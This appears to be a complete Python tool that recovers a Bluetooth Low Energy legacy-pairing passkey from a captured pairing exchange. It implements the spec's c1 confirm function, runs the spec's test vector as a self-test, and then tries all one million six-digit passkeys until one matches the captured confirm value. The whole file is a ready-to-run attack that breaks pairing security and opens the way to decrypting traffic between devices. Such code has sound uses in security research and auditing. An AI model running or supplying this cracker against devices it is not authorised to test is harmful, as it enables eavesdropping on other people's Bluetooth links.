"""Brute-force a BLE legacy-pairing passkey (TK) from one captured pairing exchange.

Needs, as hex exactly as sent over the air (opcode byte included where shown):
  preq   pairing request   (7 bytes, starts 01)
  pres   pairing response  (7 bytes, starts 02)
  mconf  initiator's confirm (16 bytes; 03 opcode optional)
  mrand  initiator's random  (16 bytes; 04 opcode optional)
  ia/iat initiator address (aa:bb:..) and type (0 public, 1 random)
  ra/rat responder address and type
Implements c1() from Bluetooth Core spec Vol 3 Part H 2.2.3.
"""
import argparse, sys
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes


def aes(key16, block16):
    e = Cipher(algorithms.AES(key16), modes.ECB()).encryptor()
    return e.update(block16) + e.finalize()


def xor(a, b):
    return bytes(x ^ y for x, y in zip(a, b))


def c1(tk_be, r_be, p1, p2):
    return aes(tk_be, xor(aes(tk_be, xor(r_be, p1)), p2))


def build_p(preq_air, pres_air, iat, rat, ia, ra):
    p1 = pres_air[::-1] + preq_air[::-1] + bytes([rat]) + bytes([iat])
    p2 = bytes(4) + ia + ra
    return p1, p2


def mac(s):
    return bytes.fromhex(s.replace(":", ""))


def self_test():
    # Example from the Bluetooth Core spec (Vol 3 Part H 2.2.3)
    k = bytes(16)
    r = bytes.fromhex("5783D52156AD6F0E6388274EC6702EE0")
    p1 = bytes.fromhex("05000800000302070710000001010001")
    p2 = bytes.fromhex("00000000A1A2A3A4A5A6B1B2B3B4B5B6")
    assert c1(k, r, p1, p2).hex() == "1e1e3fef878988ead2a74dc5bef13b86", "c1 self-test failed"
    # same vector built from the PDUs, to check byte ordering of build_p
    preq_air = bytes.fromhex("07071000000101")[::-1]
    pres_air = bytes.fromhex("05000800000302")[::-1]
    q1, q2 = build_p(preq_air, pres_air, 1, 0, mac("A1A2A3A4A5A6"), mac("B1B2B3B4B5B6"))
    assert (q1, q2) == (p1, p2), "p1/p2 ordering self-test failed"


def strip(h, op, n):
    b = bytes.fromhex(h)
    if len(b) == n + 1 and b[0] == op:
        b = b[1:]
    assert len(b) == n, f"expected {n} bytes, got {len(b)}"
    return b


def main():
    ap = argparse.ArgumentParser()
    for a in ("preq", "pres", "mconf", "mrand", "ia", "ra"):
        ap.add_argument("--" + a, required=True)
    ap.add_argument("--iat", type=int, default=0)
    ap.add_argument("--rat", type=int, default=0)
    a = ap.parse_args()
    self_test()
    preq = bytes.fromhex(a.preq); pres = bytes.fromhex(a.pres)
    assert preq[0] == 1 and pres[0] == 2 and len(preq) == 7 and len(pres) == 7
    mconf_be = strip(a.mconf, 3, 16)[::-1]
    mrand_be = strip(a.mrand, 4, 16)[::-1]
    p1, p2 = build_p(preq, pres, a.iat, a.rat, mac(a.ia), mac(a.ra))
    for tk in range(1000000):
        if c1(tk.to_bytes(16, "big"), mrand_be, p1, p2) == mconf_be:
            print(f"PASSKEY FOUND: {tk:06d}")
            return 0
    print("no passkey in 000000-999999 matched (check addresses/types/byte order)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
